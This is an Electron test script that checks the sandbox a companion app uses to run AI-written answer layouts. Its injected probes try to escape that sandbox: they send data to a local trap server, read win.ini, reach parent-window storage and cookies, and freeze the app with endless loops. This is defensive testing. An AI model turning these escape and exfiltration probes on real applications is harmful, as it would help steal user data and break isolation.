// Tries to break out of the sandbox that runs the AI's layouts, freezes it, and streams an answer into it.
// Build first, and run "npm run shots" once for the sample data. Usage: electron spike/sandbox.cjs [--real], where --real only draws answers saved by the AI test.
const { app, BrowserWindow } = require('electron'), fs = require('fs'), http = require('http'), path = require('path')
app.setPath('userData', path.resolve('spike/work/sandbox'))
setTimeout(() => { console.log('TIMEOUT'); app.exit(1) }, 90000)
process.on('unhandledRejection', (e) => { console.log(e); app.exit(1) })
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
let failed = 0
const check = (name, ok, more = '') => { if (!ok) failed++; console.log(ok ? 'ok  ' : 'FAIL', name, more) }
const { facts } = JSON.parse(fs.readFileSync('spike/work/facts.json'))
const FULL = `**Vex** is the pick if you want to stop Ahri's dashes.
<script>
const [foe, setFoe] = useState(ahri_mid.hardest[0])
const why = { Aurora: "Outranges her and dodges Charm.", Vex: 'Fear stops her dashes.' }
</script>
<Card title="Picks into Ahri">
<ChampionPicker of={ahri_mid.hardest} value={foe} onChange={setFoe} />
<Row><Stat label={\`Ahri wins into \${foe.name}\`} value={foe.winRate} /><Stat label="Your side wins" value={percent(1 - foe.winRate)} /><Stat label="Games" value={foe.games} /></Row>
{why[foe.name] && <Note>{why[foe.name]}</Note>}
</Card>
<script>const [cs, setCs] = useState(6)</script>
<Card title="What more farm pays"><Slider label="CS a minute" min={4} max={10} step={0.5} value={cs} onChange={setCs} /><Row><Stat label="Gold by 20 min" value={cs * 20 * 20} /><Stat label="Typed" value="55%" /></Row></Card>
Buy <Item name="Zhonya's Hourglass" /> into <Champ name="Zed" />, and she still wins {ahri_mid.winRate} overall.`

app.whenReady().then(async () => {
  const hits = []
  const trap = http.createServer((q, r) => { hits.push(q.url); r.setHeader('access-control-allow-origin', '*'); r.end('hi') })
  trap.on('upgrade', (q, s) => { hits.push(`ws ${q.url}`); s.destroy() })
  await new Promise((r) => trap.listen(0, '127.0.0.1', r))
  const at = `localhost:${trap.address().port}`
  await fetch(`http://127.0.0.1:${trap.address().port}/control`)
  check('the trap notices visitors', hits.splice(0).join() === '/control')

  const open = async (size = {}, known = facts) => {
    const w = new BrowserWindow({ width: 1360, height: 900, show: false, ...size, webPreferences: { preload: path.resolve('spike/work/stub.cjs'), contextIsolation: false, sandbox: false, offscreen: true, backgroundThrottling: false } })
    w.said = []
    w.webContents.on('console-message', (e) => w.said.push(e.message))
    await w.loadFile(path.resolve('out/renderer/index.html'))
    await sleep(600)
    w.js = (code) => w.webContents.executeJavaScript(code)
    await w.js(`document.querySelectorAll('.tab')[2].click();new Promise((r)=>setTimeout(r,300))`)
    await w.js(`window.send=(e)=>window.__chat.forEach((f)=>f({conversationId:window.__id,...e}));send({type:'start',question:'First'});send({type:'done'});new Promise((r)=>setTimeout(()=>{document.querySelector('[aria-label="Open full chat"]').click();setTimeout(r,400)},200))`)
    await w.js(`send({type:'start',question:'Who should I pick into Ahri?'});${JSON.stringify(known)}.forEach((f)=>send({type:'data',...f}))`)
    return w
  }
  const whole = async (w, text) => { await w.js(`send({type:'text',itemId:'a',delta:${JSON.stringify(text)}});send({type:'done'})`); await sleep(900) }
  const last = (w, sel) => w.js(`[...[...document.querySelectorAll('.msg.assistant')].at(-1).querySelectorAll(${JSON.stringify(sel)})].map((e)=>e.textContent)`)

  const escape = async () => { // What the AI's code can reach.
    const w = await open()
    await w.js(`new WebSocket('ws://${at}/control');new Promise((r)=>setTimeout(r,400))`)
    check('the trap can be reached from the app’s own window', hits.splice(0).join() === 'ws /control')
    await whole(w, `<script>
const [got, setGot] = useState('')
const u = 'http://${at}'
const sees = ['document', 'window', 'parent', 'top', 'companion', 'require', 'process', 'localStorage'].filter((n) => typeof self[n] !== 'undefined')
const go = () => {
  const done = []; const no = () => {}
  const t = (n, f) => { try { const x = f(); done.push(n); if (x && x.catch) x.catch(no) } catch (e) {} }
  t('fetch', () => fetch(u + '/fetch')); t('no-cors', () => fetch(u + '/nocors', { mode: 'no-cors', method: 'POST', body: 'x' }))
  t('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', u + '/xhr'); x.send() })
  t('ws', () => new WebSocket('ws://${at}/ws')); t('events', () => new EventSource(u + '/events'))
  t('scripts', () => importScripts(u + '/scripts')); t('import', () => import(u + '/import'))
  t('worker', () => new Worker(URL.createObjectURL(new Blob(['fetch("' + u + '/worker");importScripts("' + u + '/worker2")']))))
  t('file', () => fetch('file:///C:/Windows/win.ini').then(() => fetch(u + '/file')))
  t('font', () => new FontFace('x', 'url(' + u + '/font)').load())
  setGot(done.join())
}
</script><Note>sees:{sees.join()}</Note><Button onClick={go}>go</Button><Note>tried:{got}</Note>`)
    check('code sees no page, app or storage', (await last(w, '.a-note'))[0] === 'sees:', JSON.stringify(await last(w, '.a-note')))
    await w.js(`[...document.querySelectorAll('.msg.assistant button')].find((b)=>b.textContent==='go').click()`)
    await sleep(1500)
    check('code reaches no network', hits.length === 0, `${(await last(w, '.a-note'))[1]} | hits: ${hits.join() || 'none'}`)
    hits.length = 0

    // The same from the frame around it, in case code ever got out of its worker.
    const frames = () => w.webContents.mainFrame.frames
    const inside = (code) => frames()[0].executeJavaScript(`(async()=>{try{return String(await (${code}))}catch(e){return 'blocked: '+e.name}})()`)
    check('one frame per answer', frames().length === 1)
    for (const [n, code] of Object.entries({ app: 'typeof window.companion', parentApp: 'parent.companion', topPage: 'top.document.title', storage: 'localStorage.length', cookies: 'document.cookie' })) { const r = await inside(code); check(`frame: ${n}`, r === 'undefined' || r.startsWith('blocked'), r) }
    const u = `http://${at}`
    for (const code of [`fetch('${u}/f')`, `new Image().src='${u}/img'`, `document.body.innerHTML='<style>body{background:url(${u}/css)}</style><link rel=stylesheet href=${u}/link><link rel=prefetch href=${u}/prefetch><iframe src=${u}/inner></iframe><video src=${u}/video></video>'`, `navigator.sendBeacon('${u}/beacon')`, `window.open('${u}/open')`, `new WebSocket('ws://${at}/ws2')`,
      `(()=>{const f=document.createElement('form');f.action='${u}/form';document.body.append(f);f.submit()})()`, `(()=>{const a=document.createElement('a');a.href='${u}/link';a.target='_top';document.body.append(a);a.click()})()`,
      `(()=>{const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${u}/refresh';document.head.append(m)})()`]) { if (frames()[0]) await inside(code).catch(() => {}); await sleep(250) }
    if (frames()[0]) void inside(`location.href='${u}/navigate?secret'`).catch(() => {})
    await sleep(1500)
    check('the frame reaches no network either', hits.length === 0, `hits: ${hits.join() || 'none'}`)
    check('the app is still there', await w.js(`location.href.endsWith('index.html') && !!document.querySelector('.composer')`))
    w.destroy()
  }

  const freeze = async () => { // Code that never ends, on a click and from the start.
    const w = await open()
    await whole(w, '<Note>before</Note><Button onClick={() => { while (true) {} }}>hang</Button>')
    await w.js(`window.gaps=0;window.lastTick=performance.now();setInterval(()=>{const n=performance.now();gaps=Math.max(gaps,n-lastTick);lastTick=n},20);[...document.querySelectorAll('.msg.assistant button')].find((b)=>b.textContent==='hang').click()`)
    await sleep(1000)
    await w.js(`document.querySelectorAll('.tab')[3].click();new Promise((r)=>setTimeout(r,300))`)
    check('the app still answers clicks during an endless loop', await w.js(`document.querySelectorAll('.tab')[3].classList.contains('on')`))
    check('the app never stalls', (await w.js('gaps')) < 250, `longest pause ${Math.round(await w.js('gaps'))} ms`)
    w.destroy()
    const w2 = await open()
    await whole(w2, 'Text first.\n<Note>before</Note><script>while (true) {}</script>')
    await sleep(3200)
    check('stuck code is shut down', (await last(w2, '.a-note')).join().includes('stopped responding') && (await w2.js(`document.querySelectorAll('iframe').length`)) === 0, JSON.stringify(await last(w2, '.text')))
    w2.destroy()
    const w3 = await open()
    await whole(w3, `<script>for (let i = 0; i < 50; i++) self.postMessage(JSON.stringify({ tree: [{ t: 'Note', k: 'x', p: {}, c: ['forged'] }, { t: 'Card', k: 'y', p: { title: { a: 1 } }, c: [{ t: 'Stat', k: 'z', p: { value: { a: 1 }, label: [] }, c: [] }, null] }, { t: 'ChampionPicker', k: 'q', p: { of: [{ name: 'X', icon: 'http://${at}/icon' }, { name: 'Y', icon: 'https://ddragon.leagueoflegends.com/a.png?secret=1' }] }, c: [] }] }))</script><Note>real</Note>`)
    check('forged messages can’t break the chat', await w3.js(`!!document.querySelector('.composer')`) && hits.length === 0 && (await w3.js(`document.querySelectorAll('.msg.assistant .a-choices img').length`)) === 0)
    w3.destroy()
  }

  const stream = async (name, text, known) => { // The answer as it arrives, with a champion picked and a slider moved part way.
    const w = await open(known && { height: 1200 }, known), real = !!known
    const r = await w.js(`(async()=>{
      const sleep=(ms)=>new Promise((r)=>setTimeout(r,ms)), msg=()=>[...document.querySelectorAll('.msg.assistant')].at(-1)
      let symbols=0, firstCard=0, picked, moved, vanished=0, most=0, n=0, sample=''
      for (const d of ${JSON.stringify(text.match(/[\s\S]{1,7}/g))}) {
        send({type:'text',itemId:'a',delta:d}); n++; await sleep(12)
        const t=msg()?.textContent??''; if(/\\*\\*|<\\/|[<>{}]|useState|=>/.test(t)){symbols++;sample=t.slice(-80)}
        const cards=document.querySelectorAll('.msg .a-card, .msg .a-map').length; if(cards&&!firstCard)firstCard=n; if(cards<most)vanished++; most=Math.max(most,cards)
        const b=document.querySelectorAll('.msg .a-choices button')[1]; if(b&&!picked){b.click();picked=b.querySelector('.champ').textContent}
        const k=document.querySelector('.msg .a-slider input'); if(k&&!moved){moved='9';Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set.call(k,'9');k.dispatchEvent(new Event('input',{bubbles:true}))}
      }
      send({type:'done'}); await sleep(700)
      return {pieces:n,firstCard,symbols,sample,vanished,picked,on:document.querySelector('.msg .a-choices [aria-pressed=true] .champ')?.textContent,slider:document.querySelector('.msg .a-slider input')?.value,shown:!!document.querySelector('.msg .a-card, .msg .a-map'),stats:[...document.querySelectorAll('.msg .a-stat')].map((e)=>e.textContent),end:msg().textContent.slice(-160)}
    })()`)
    console.log(name, JSON.stringify(r))
    check('no code or symbols ever show', r.symbols === 0)
    check(real ? 'the layout appears' : 'the layout appears before the answer ends', real ? r.shown : r.firstCard > 0 && r.firstCard < r.pieces, `${r.firstCard} of ${r.pieces}`)
    check('cards never flicker away', r.vanished === 0)
    check('a pick made part way stays', real || (r.on === r.picked && r.stats[0].includes('48.3%')))
    check('a slider moved part way stays', real || (r.slider === '9' && r.stats.some((s) => s.includes('3,600'))))
    check('rates are shown as percentages', !r.stats.some((s) => /(?:^|\D)0\.\d$/.test(s)))
    check('nothing went wrong while drawing', !w.said.some((m) => m.includes('Answer layout')), w.said.filter((m) => m.includes('Answer layout')).join())
    for (const theme of ['light', 'dark']) { await w.js(`document.documentElement.dataset.theme='${theme}';new Promise((r)=>setTimeout(r,500))`); fs.writeFileSync(`spike/work/jsx-${name}-${theme}.png`, (await w.webContents.capturePage()).toPNG()) }
    w.destroy()
  }
  const saved = process.argv.includes('--real') ? fs.readdirSync('spike/work/jsx').map((f) => JSON.parse(fs.readFileSync(`spike/work/jsx/${f}`))) : null
  await Promise.all(saved ? saved.map((a, i) => stream(`real${i}`, a.text, a.facts)) : [escape(), freeze(), stream('sample', FULL)])
  trap.close()
  console.log(failed ? `${failed} FAILED` : 'All good'); app.exit(failed ? 1 : 0)
})
app.on('window-all-closed', () => {})
